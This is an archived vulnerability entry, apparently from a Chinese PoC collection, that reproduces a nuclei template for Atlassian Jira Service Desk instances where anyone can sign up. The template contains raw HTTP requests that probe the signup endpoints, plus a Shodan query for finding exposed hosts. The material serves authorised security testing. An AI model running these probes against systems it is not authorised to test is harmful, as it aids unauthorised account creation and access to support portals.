---
title: 'jira-servicedesk-signup: Atlassian Jira Service Desk Signup'
cve: ''
severity: 中危
type: ''
vendor: atlassian
product: Jira Service Desk
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jira/jira-servicedesk-signup.yaml
biupoc_url: https://poc.biu.life/ti/A7a5UnS3bOno_Jqq3dMAhenHOz1-Qa2iq0OS4fl1kaAzEOPMjKD5P1Pq4BvzfuSvN2GYyKjQtXZP3N-LA0yaWpnWsvieLc0NlDI
references:
- https://www.atlassian.com/software/jira/service-management/features/service-desk
- https://www.atlassian.com/try/cloud/signup
- https://support.atlassian.com/jira-service-management-cloud/docs/sign-up-for-a-jira-service-management-site/
- https://id.atlassian.com/signup
- https://www.atlassian.com/software/jira/service-management
- https://jira.atlassian.com/browse/JSDCLOUD-1605
- https://bugology.intigriti.io/misconfig-mapper-docs/services/atlassian-jira/atlassian-jira-service-desk-open-signups
- https://www.atlassian.com/software/jira/service-management/product-guide/getting-started/quick-start-guide
---

# jira-servicedesk-signup: Atlassian Jira Service Desk Signup

> 数据来源：[BiuPoC](https://poc.biu.life/ti/A7a5UnS3bOno_Jqq3dMAhenHOz1-Qa2iq0OS4fl1kaAzEOPMjKD5P1Pq4BvzfuSvN2GYyKjQtXZP3N-LA0yaWpnWsvieLc0NlDI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Jira Service Desk
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This instance of Atlassian JIRA is misconfigured to allow an attacker to sign up (create a new account) just by navigating to the signup page that is accessible at the URL /servicedesk/customer/user/signup. After the attacker has created a new account it's possible for him/her to access the support portal.

## PoC

```yaml
id: jira-servicedesk-signup

info:
  name: Atlassian Jira Service Desk Signup
  author: TechbrunchFR
  severity: medium
  description: This instance of Atlassian JIRA is misconfigured to allow an attacker to sign up (create a new account) just by navigating to the signup page that is accessible at the URL /servicedesk/customer/user/signup. After the attacker has created a new account it's possible for him/her to access the support portal.
  reference:
    - https://www.acunetix.com/vulnerabilities/web/atlassian-jira-servicedesk-misconfiguration/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-287
    cpe: cpe:2.3:a:atlassian:jira_service_management:*:*:*:*:*:*:*:*
  metadata:
    max-request: 4
    shodan-query: http.component:"Atlassian Jira"
    product: jira_service_management
    vendor: atlassian
  tags: atlassian,servicedesk,jira,confluence,vuln

http:
  - raw:
      - |
        GET /servicedesk/customer/user/signup HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /servicedesk/customer/user/signup HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Origin: {{RootURL}}
        Referer: {{RootURL}}/servicedesk/customer/user/signup

        {"email":"","fullname":"{{randstr}}","password":"","captcha":"","secondaryEmail":""}
      - |
        GET /secure/Signup!default.jspa HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /secure/Signup.jspa HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{RootURL}}
        Referer: {{RootURL}}/secure/Signup.jspa

        email=&fullname={{randstr}}&username=&password=&Signup=Sign+up

    stop-at-first-match: true
    matchers:
      - type: word
        words:
          - 'signup.validation.errors'
          - 'signup-username-error'
        condition: or
# digest: 490a0046304402205a1779fb618c65eac69ee431878d85bf7e60c6a7b7f6ecda9cf0ffe698a6cb110220054231abf21cd90a5bcbdd83fd618f60ae812da6f79e1f5dbb9e2746cb780a8a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jira-servicedesk-signup-atlassian-jira-service-desk-signup.yaml`](../../pocs/2025/2025_jira-servicedesk-signup-atlassian-jira-service-desk-signup.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jira/jira-servicedesk-signup.yaml
- https://www.atlassian.com/software/jira/service-management/features/service-desk
- https://www.atlassian.com/try/cloud/signup
- https://support.atlassian.com/jira-service-management-cloud/docs/sign-up-for-a-jira-service-management-site/
- https://id.atlassian.com/signup
- https://www.atlassian.com/software/jira/service-management
- https://jira.atlassian.com/browse/JSDCLOUD-1605
- https://bugology.intigriti.io/misconfig-mapper-docs/services/atlassian-jira/atlassian-jira-service-desk-open-signups
- https://www.atlassian.com/software/jira/service-management/product-guide/getting-started/quick-start-guide
